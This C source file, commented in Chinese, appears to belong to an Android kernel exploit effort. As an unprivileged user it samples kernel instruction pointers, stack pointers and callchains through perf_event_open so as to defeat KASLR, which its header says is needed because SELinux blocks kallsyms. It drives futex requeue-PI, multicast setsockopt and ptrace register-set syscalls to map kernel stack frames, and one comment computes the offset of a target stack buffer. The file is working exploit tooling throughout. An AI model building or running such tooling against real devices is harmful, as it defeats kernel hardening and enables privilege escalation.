/* perf_ip.c — 采样内核 IP（可选 SP），用来反推 KASLR slide / 栈深度。
 *
 * 用法: perf_ip <秒> [regs]
 *   默认只采 IP；regs=1 时同时采中断上下文的 SP（PERF_SAMPLE_REGS_INTR）。
 *
 * 背景：设备 /proc/kallsyms 被 SELinux 拒绝，data_addr() 依赖的
 * kernel_phys_load 从未验证。perf_event_paranoid=-1 时非特权也能采内核 IP，
 * 拿到的绝对地址可以离线匹配 OTA 符号表反推 slide。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <signal.h>
#include <sys/time.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef PERF_REG_ARM64_SP
#define PERF_REG_ARM64_SP 31
#endif

#define MAX_SAMPLES 200000

struct sample_pair {
  uint64_t ip;
  uint64_t sp;
  uint64_t nr;
  uint64_t cc[16];
};

static int perf_open(struct perf_event_attr *attr, pid_t pid, int cpu,
                     int group_fd, unsigned long flags) {
  return (int)syscall(__NR_perf_event_open, attr, pid, cpu, group_fd, flags);
}

static int pair_cmp(const void *a, const void *b) {
  const struct sample_pair *pa = (const struct sample_pair *)a;
  const struct sample_pair *pb = (const struct sample_pair *)b;
  uint64_t ka = pa->ip & ~0xFULL;
  uint64_t kb = pb->ip & ~0xFULL;
  if (ka < kb) return -1;
  if (ka > kb) return 1;
  return 0;
}

static volatile sig_atomic_t g_stop = 0;
static void on_alarm(int sig) { (void)sig; g_stop = 1; }

#ifndef FUTEX_WAIT_REQUEUE_PI
#define FUTEX_WAIT_REQUEUE_PI 11
#endif

/* 循环 FUTEX_WAIT_REQUEUE_PI（1ms 超时），制造 futex_wait_requeue_pi 帧 */
static void loop_futex(void) {
  static uint32_t w, pi;
  struct timespec to;
  {
    struct timespec t2;
    clock_gettime(CLOCK_MONOTONIC, &t2);
    t2.tv_nsec += 2000000;
    if (t2.tv_nsec >= 1000000000) { t2.tv_sec++; t2.tv_nsec -= 1000000000; }
    errno = 0;
    long r = syscall(SYS_futex, &w, FUTEX_WAIT_REQUEUE_PI, 0, &t2, &pi, 0);
    printf("futex one-shot ret=%ld errno=%d\n", r, errno);
  }
  while (!g_stop) {
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_nsec += 1000;   /* 1us：让 fwrp 自己代码占比更高 */
    if (to.tv_nsec >= 1000000000) { to.tv_sec++; to.tv_nsec -= 1000000000; }
    syscall(SYS_futex, &w, FUTEX_WAIT_REQUEUE_PI, 0, &to, &pi, 0);
  }
}

/* 循环 setsockopt(SOL_IP, MCAST_JOIN_SOURCE_GROUP, 0x108)，制造 ip_setsockopt 帧 */
static void loop_setsock(void) {
  int fd = (int)syscall(SYS_socket, 2 /*AF_INET*/, 1 /*SOCK_STREAM*/, 0);
  static unsigned char buf[0x108];
  while (!g_stop) {
    syscall(SYS_setsockopt, fd, 0 /*SOL_IP*/, 46, buf, 0x108);
  }
}

static long now_ns(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return ts.tv_sec * 1000000000L + ts.tv_nsec;
}

#ifndef PTRACE_SETREGSET
#define PTRACE_SETREGSET 0x4205
#endif
#ifndef NT_PRFPREG
#define NT_PRFPREG 2
#endif

/* 循环 PTRACE_SETREGSET(NT_PRFPREG)：fpr_set 在栈上留 0x210 字节缓冲区
 * （OTA：链深 0x210 + 帧 0x280，缓冲区 sp+0x20 → B=S-0x470）。
 * 用 SP 聚类验证设备上的真实链深。 */
static void loop_ptrace(void) {
  pid_t child = fork();
  if (child == 0) {
    syscall(SYS_ptrace, 0 /*PTRACE_TRACEME*/, 0, 0, 0);
    raise(SIGSTOP);
    for (;;) pause();
  }
  if (child < 0) {
    fprintf(stderr, "fork failed errno=%d\n", errno);
    return;
  }
  int st = 0;
  waitpid(child, &st, 0);
  static unsigned char fbuf[0x210];
  struct iovec iov;
  iov.iov_base = fbuf;
  iov.iov_len = sizeof(fbuf);
  while (!g_stop) {
    syscall(SYS_ptrace, PTRACE_SETREGSET, child, NT_PRFPREG, &iov);
  }
  kill(child, SIGKILL);
}

/* 同一进程先跑 futex 再跑 setsockopt：两次的栈顶相同，SP 分布可直接比较 */
static void loop_futex_until(long end) {
  static uint32_t w, pi;
  struct timespec to;
  while (!g_stop && now_ns() < end) {
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_nsec += 1000;
    if (to.tv_nsec >= 1000000000) { to.tv_sec++; to.tv_nsec -= 1000000000; }
    syscall(SYS_futex, &w, FUTEX_WAIT_REQUEUE_PI, 0, &to, &pi, 0);
  }
}


int main(int argc, char **argv) {
  double seconds = (argc > 1) ? atof(argv[1]) : 2.0;
  int want_regs = (argc > 2) ? atoi(argv[2]) : 0;
  long page = sysconf(_SC_PAGESIZE);
  int data_pages = 64;

  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  /* 用硬件 CPU 周期而不是 SW_CPU_CLOCK：后者由 hrtimer 投递，采样 IP 会
   * 严重偏向中断/hrtimer 代码，采不到目标函数。 */
  attr.type = PERF_TYPE_HARDWARE;
  attr.config = PERF_COUNT_HW_CPU_CYCLES;
  attr.sample_period = 2000;               /* 每 2000 周期采一次 */
  attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_CALLCHAIN;
  if (want_regs) {
    attr.sample_type |= PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = 1ULL << PERF_REG_ARM64_SP;
  }
  attr.exclude_user = 1;
  attr.exclude_kernel = 0;
  attr.disabled = 0;
  attr.wakeup_events = 1;

  int fd = perf_open(&attr, 0, -1, -1, 0);
  if (fd < 0) {
    fprintf(stderr, "perf_event_open failed errno=%d (%s)\n", errno,
            strerror(errno));
    return 1;
  }

  size_t map_len = (size_t)(1 + data_pages) * (size_t)page;
  void *base = mmap(NULL, map_len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (base == MAP_FAILED) {
    fprintf(stderr, "mmap failed errno=%d\n", errno);
    return 1;
  }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)base;
  char *data = (char *)base + page;
  size_t data_size = map_len - (size_t)page;

  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = on_alarm;
  sigaction(SIGALRM, &sa, NULL);
  struct itimerval it;
  memset(&it, 0, sizeof(it));
  it.it_value.tv_sec = (time_t)seconds;
  it.it_value.tv_usec = (suseconds_t)((seconds - (double)(time_t)seconds) * 1e6);
  if (it.it_value.tv_sec == 0 && it.it_value.tv_usec == 0)
    it.it_value.tv_usec = 100000;
  setitimer(ITIMER_REAL, &it, NULL);

  /* 制造内核态时间：nanosleep 会在 hrtimer/schedule 里待一会儿。 */
  int loop_mode = (argc > 3) ? atoi(argv[3]) : 0;
  int want_raw = (argc > 4) ? atoi(argv[4]) : (loop_mode == 4);
  if (loop_mode == 4) loop_mode = 0;
  long end = now_ns() + (long)(seconds * 1e9);
  if (loop_mode == 1) {
    loop_futex();            /* 不返回，靠下面的 alarm 退出 */
  } else if (loop_mode == 2) {
    loop_setsock();
  } else if (loop_mode == 3) {
    long mid = now_ns() + (long)(seconds * 1e9 / 2);
    loop_futex_until(mid);
    printf("PHASE 2\n");
    fflush(stdout);
    loop_setsock();
  } else if (loop_mode == 5) {
    loop_ptrace();
  } else {
    while (now_ns() < end) {
      struct timespec req = {0, 1000};
      nanosleep(&req, NULL);
      syscall(SYS_getpid);
    }
  }

  /* 循环已因 alarm 退出 */
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);

  __sync_synchronize();
  uint64_t head = meta->data_head;
  uint64_t tail = meta->data_tail;
  size_t used = (size_t)(head - tail);
  if (used > data_size) used = data_size;

  static struct sample_pair pairs[MAX_SAMPLES];
  int n = 0;
  size_t off = 0;
  while (off + sizeof(struct perf_event_header) <= used && n < MAX_SAMPLES) {
    struct perf_event_header *h =
        (struct perf_event_header *)(data + ((tail + off) % data_size));
    if (h->size < sizeof(*h) || off + h->size > used) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      char *p = (char *)h + sizeof(*h);
      char *hend = (char *)h + h->size;
      uint64_t ip = 0, sp = 0;
      if (p + 8 <= hend) { memcpy(&ip, p, 8); p += 8; }
      if (p + 8 <= hend) { p += 8; }               /* tid */
      pairs[n].nr = 0;
      if (p + 8 <= hend) {
        uint64_t nr = 0;
        memcpy(&nr, p, 8); p += 8;
        if (nr > 16) nr = 16;
        for (uint64_t q = 0; q < nr && p + 8 <= hend; q++) {
          memcpy(&pairs[n].cc[q], p, 8); p += 8;
        }
        pairs[n].nr = nr;
      }
      if (want_regs && p + 8 <= hend) {
        uint64_t abi = 0;
        memcpy(&abi, p, 8);
        p += 8;
        if (abi == PERF_SAMPLE_REGS_ABI_64 && p + 8 <= hend) {
          memcpy(&sp, p, 8);
          p += 8;
        }
      }
      pairs[n].ip = ip;
      pairs[n].sp = sp;
      n++;
    }
    off += h->size;
  }
  meta->data_tail = head;

  printf("samples=%d used=%zu\n", n, used);
  if (want_raw) {
    for (int k = 0; k < n; k++) {
      printf("raw ip=0x%016llx sp=0x%016llx nr=%llu cc=",
             (unsigned long long)pairs[k].ip,
             (unsigned long long)pairs[k].sp,
             (unsigned long long)pairs[k].nr);
      for (uint64_t q = 0; q < pairs[k].nr; q++)
        printf("0x%llx,", (unsigned long long)pairs[k].cc[q]);
      printf("\n");
    }
    close(fd);
    return 0;
  }
  qsort(pairs, (size_t)n, sizeof(pairs[0]), pair_cmp);

  int i = 0;
  while (i < n) {
    int j = i;
    uint64_t key = pairs[i].ip & ~0xFULL;
    uint64_t sp_min = ~0ULL, sp_max = 0;
    while (j < n && (pairs[j].ip & ~0xFULL) == key) {
      if (pairs[j].sp) {
        if (pairs[j].sp < sp_min) sp_min = pairs[j].sp;
        if (pairs[j].sp > sp_max) sp_max = pairs[j].sp;
      }
      j++;
    }
    if (j - i >= 2) {
      if (want_regs && sp_max)
        printf("ip=0x%016llx n=%d sp=[0x%llx..0x%llx]\n",
               (unsigned long long)key, j - i,
               (unsigned long long)sp_min, (unsigned long long)sp_max);
      else
        printf("ip=0x%016llx n=%d\n", (unsigned long long)key, j - i);
    }
    i = j;
  }
  close(fd);
  return 0;
}
